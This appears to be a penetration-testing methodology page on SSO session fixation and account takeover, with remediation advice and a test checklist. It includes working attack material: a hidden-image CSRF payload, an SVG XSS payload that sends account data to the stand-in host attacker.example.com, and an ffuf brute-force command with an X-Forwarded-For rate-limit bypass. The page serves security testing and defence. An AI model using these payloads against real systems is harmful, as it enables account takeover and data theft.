# SSO Login Session Fixation

## Overview

SSO session fixation via session identifier not bound to initiating browser, or CSRF-unprotected SSO initiation. Three patterns: (1) CSRF-forced approval redirect, (2) one-click ATO w/ predictable session IDs, (3) zero-click: stored SVG XSS + CORS misconfiguration + weak CSP.

## Indicators

- SSO approval endpoint (`/idp/approval`, `/sso/callback`) accepts `req` or `session_id` param via GET without CSRF protection
- SSO initiation endpoint reachable via GET, doesn't enforce `SameSite=Strict` cookies
- `req`/`session_id` visible in HTML source of login page or redirect URL
- Session ID not rotated after successful SSO auth (session fixation)
- API subdomain reflects `Origin` with `Access-Control-Allow-Credentials: true`
- Static content subdomain serves user-uploaded files with permissive CSP (`*.target.example.com 'unsafe-inline'`)
- Invitation/registration codes are short numeric strings with no rate limiting

---

## Variant 1: Basic SSO Session Fixation via CSRF on Approval Endpoint

### Normal SSO Flow

```
1. User clicks "Login with SSO"
2. App creates request: GET /idp/authorize?req=RANDOM_ID
3. User authenticates at IdP
4. IdP redirects: GET /idp/approval?req=RANDOM_ID
5. App validates req, creates session for authenticated user
```

### Vulnerability

`/idp/approval?req=<ID>` not CSRF-protected. Req ID embedded in SSO button on login page or visible in redirect.

### Attack Flow

```
1. Attacker visits "Login with SSO" → obtains req ID: req=ATTACKER_KNOWN_ID
2. Crafts: https://target.example.com/idp/approval?req=ATTACKER_KNOWN_ID
3. Delivers to victim (phishing, CSRF)
4. Victim clicks → authenticates at IdP with own credentials
5. IdP calls /idp/approval?req=ATTACKER_KNOWN_ID with victim's session
6. App creates session tied to ATTACKER_KNOWN_ID
7. Attacker controls ATTACKER_KNOWN_ID → accesses app as victim
```

### Remediation

- Bind `req` to initiating user's browser session (cookie/nonce)
- Add CSRF token to approval endpoint
- Validate session completing approval is same session that initiated it
- Implement PKCE-style flow: code challenge stored server-side, verified on completion

---

## Variant 2: Forced Session Fixation + CSRF on SSO Initiation (One-Click ATO)

SSO initiation lacks anti-CSRF token verification. `session_id` at flow start is predictable/reusable. After victim authenticates, session upgraded in-place (not rotated) → attacker's pre-captured session ID becomes authenticated.

```html
<img src="https://target.example.com/sso/init?session_id=ATTACKER_SESSION&redirect=/dashboard" width=0>
```

**Test Checklist:**
- [ ] SSO redirect URL CSRF-protected?
- [ ] SSO initiation sets predictable session token?
- [ ] Session upgrade retains original session ID after auth?
- [ ] SSO state params validated against initiating browser fingerprint/IP?

---

## Variant 3: Zero-Click ATO via Misconfiguration Chain

**Component 1: Weak CSP on subdomain**
```
Content-Security-Policy: default-src 'self' *.target.example.com 'unsafe-inline'
```

**Component 2: CORS misconfiguration on API**
```
Access-Control-Allow-Origin: https://cdn.target.example.com
Access-Control-Allow-Credentials: true
```

**Component 3: Stored SVG XSS on CDN subdomain**
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="
  fetch('https://api.target.example.com/v1/account/me', {credentials:'include'})
    .then(r=>r.json())
    .then(d=>fetch('https://attacker.example.com/collect?t='+btoa(JSON.stringify(d))))
"/>
```

**Combined Flow:**
1. Victim visits page rendering attacker's SVG
2. SVG executes JS in `cdn.target.example.com` context
3. Credentialed CORS request to `api.target.example.com` — allowed (wildcard trusted)
4. Victim's session token/account data read from API response
5. Exfiltrated to attacker — full session takeover without user interaction

Each misconfiguration low severity in isolation. Combined: critical zero-click ATO.

---

## Variant 4: Invitation Code Brute Force → Account Takeover

Short codes (6-digit numeric) + no rate limiting → brute force full keyspace.

```bash
ffuf -u https://target.example.com/api/v1/invite/validate \
     -X POST \
     -H "Content-Type: application/json" \
     -d '{"code": "FUZZ"}' \
     -w <(seq -w 0 999999) \
     -mc 200
```

**Rate limit bypass:**
```bash
-H "X-Forwarded-For: 1.2.3.FUZZ"
```

---

## Validation

1. Confirm attacker session (or exfiltrated token) grants access to victim's account data
2. Check victim received no notification, email, or MFA challenge during attack
3. Verify fixated/attacker-controlled session ID is what app uses post-authentication

---

## Key Takeaways

- SSO approval/callback endpoint must be CSRF-protected and bound to initiating browser session.
- Session IDs must rotate on authentication — never upgrade pre-known session ID in-place.
- SSO state params (`req`, `session_id`, `state`) must be unpredictable and tied to session that created them.
- Stored XSS on any subdomain within wildcard CORS or CSP policy = XSS on main application.
- When testing CORS, check all `*.domain.com` subdomains against API — any one serving attacker content and trusted becomes full CORS bypass.
- Short numeric invitation codes with no rate limiting = always brute-forceable.
